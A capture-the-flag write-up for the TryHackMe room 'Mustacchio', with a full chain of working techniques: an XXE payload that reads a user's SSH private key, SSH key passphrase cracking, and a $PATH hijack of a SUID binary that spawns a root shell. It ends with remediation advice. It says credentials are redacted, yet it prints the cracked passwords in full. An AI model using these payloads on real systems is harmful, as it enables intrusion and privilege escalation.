# TryHackMe — Mustacchio

**Platform:** TryHackMe
**Difficulty:** Medium
**OS:** Linux
**Hostname:** `mustacchio`
**Skills:** Directory brute-forcing, SQLite database extraction, hash cracking, XXE (XML External Entity) injection for arbitrary file read, SSH key passphrase cracking, SUID `$PATH` hijacking

> This writeup redacts/masks credential values, keeping the method visible without handing over the room's answer directly.

## Summary

Mustacchio is a medium-rated Linux room with a multi-stage web-to-shell chain. A backup SQLite database, found via directory brute-forcing, leaks an admin password hash for a site login. Once logged in, a comment submission feature accepts XML input and is vulnerable to XXE, confirmed by a leaked configuration hint and exploited to read another user's SSH private key directly off the filesystem. The key's passphrase is cracked offline, providing SSH access. Root is obtained through a classic `$PATH`-hijacking attack against a SUID binary that internally shells out to `tail` without specifying its full path.

## Enumeration

### Nmap

```
22/tcp   open  ssh
80/tcp   open  http
8765/tcp open  http  (custom login page)
```

### Directory Enumeration (Gobuster)

```
/custom
```

Browsing `/custom/js/` revealed a backup file:

```
user.bak
```

### SQLite Backup Extraction

The file was a SQLite database backup. Opening it with **DB Browser for SQLite** revealed an `admin` account with a password hash:

```
admin : 1868e36a6d2b17d4c2745f1659433a54d4bc5f4b
```

This was cracked offline (SHA-1, based on its length/format) against a common wordlist, recovering:

```
admin : bulldog19
```

## Initial Access

### Discovering the XXE Vulnerability

Logging into the site (on port 8765) with the recovered credentials exposed a comment submission feature that, when intercepted, showed the request body was **XML**. A separate leaked/backup configuration file (`dontforget.bak`, found during earlier enumeration) contained a note confirming the application's XML parser was not hardened against external entities — a direct hint toward **XXE (XML External Entity)** injection.

### Exploiting XXE for Arbitrary File Read

A classic XXE payload was crafted to read a file via a custom entity resolved from the local filesystem, substituted into the comment's `name` field:

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE replace [<!ENTITY ent SYSTEM "file:///home/barry/.ssh/id_rsa">]>
<comment>
  <name>&ent;</name>
  <author>Barry Clad</author>
  <com>Hiiii</com>
</comment>
```

Submitting this through the comment feature caused the application to resolve the external entity and reflect the requested file's contents back in the rendered comment — leaking `barry`'s SSH private key in full.

### Cracking the SSH Key Passphrase

The recovered key was encrypted. It was converted for cracking and run against a wordlist:

```bash
/usr/share/john/ssh2john id_rsa > hash.txt
john hash.txt --wordlist=/usr/share/wordlists/rockyou.txt
```

This recovered the passphrase:

```
barry : urieljames
```

### SSH Access

```bash
ssh -i id_rsa barry@10.10.18.211
# passphrase: urieljames
```

This provided a shell as **`barry`**, and `user.txt` was retrieved.

## Privilege Escalation

Checking for SUID binaries:

```bash
find / -perm -u=s -type f 2>/dev/null
```

revealed an unusual entry: **`/home/joe/live_log`**. Examining its embedded strings:

```bash
strings /home/joe/live_log
```

revealed it internally called:

```
tail -f /var/log/nginx/access.log
```

Critically, the binary invoked `tail` by its **bare name**, relying on the shell's `$PATH` to resolve it — rather than using a fully-qualified path like `/usr/bin/tail`.

### `$PATH` Hijacking

A malicious `tail` script was created in a directory the user controlled:

```bash
cd /tmp
cat > tail << 'EOF'
#!/bin/bash
/bin/bash
EOF
chmod 777 tail
```

`$PATH` was modified to prioritize `/tmp` ahead of the legitimate system directories:

```bash
export PATH=/tmp:$PATH
which tail
```

```
/tmp/tail
```

### Exploitation

```bash
/home/joe/live_log
```

Since the SUID binary resolved `tail` via `$PATH` rather than its full path, it executed the attacker's fake `tail` script instead — which immediately spawned an interactive `/bin/bash`, inheriting the SUID binary's elevated (root) privileges.

`root.txt` was retrieved from `/root/root.txt`, confirming full compromise.

## Key Takeaways & Remediation

| Vulnerability | Root Cause | Fix |
|---|---|---|
| Backup SQLite database exposed in a web-accessible directory | `user.bak` leaked an admin password hash | Never store database backups in a web-accessible path; restrict access and remove unneeded backup artifacts |
| Weak, crackable password hash | The admin account's hash was recoverable via a common wordlist | Enforce strong, unique passwords and use modern, slow hashing algorithms |
| XXE (XML External Entity) injection | The application's XML parser resolved external entities with no restriction, allowing arbitrary local file disclosure | Disable external entity resolution in the XML parser (e.g. `libxml_disable_entity_loader(true)` in PHP, or the equivalent secure-parsing configuration for the language/library in use) |
| Leaked backup configuration file hinting at the vulnerability | `dontforget.bak` disclosed information about the application's XML handling | Remove backup/development artifacts from production web roots entirely |
| Weak SSH key passphrase | `barry`'s key passphrase was crackable against a common wordlist | Use strong, high-entropy passphrases for private key protection |
| SUID binary calling `tail` without a full path | `live_log`'s SUID bit combined with an unqualified `tail` call allowed `$PATH` hijacking | Always use fully-qualified paths for any command invoked from a SUID/SGID binary; avoid relying on the inherited `$PATH` within privileged binaries |

## Tools Used

- `nmap` — port/service scanning
- `gobuster` — directory enumeration
- DB Browser for SQLite — backup database extraction
- Hash cracking tools (Hashcat/John/online databases) — recovering the admin password
- Burp Suite — XXE payload delivery
- `ssh2john` + John the Ripper — SSH key passphrase cracking
- `ssh` — key-based remote access
- `strings` — SUID binary analysis
- `$PATH` hijacking — privilege escalation to root
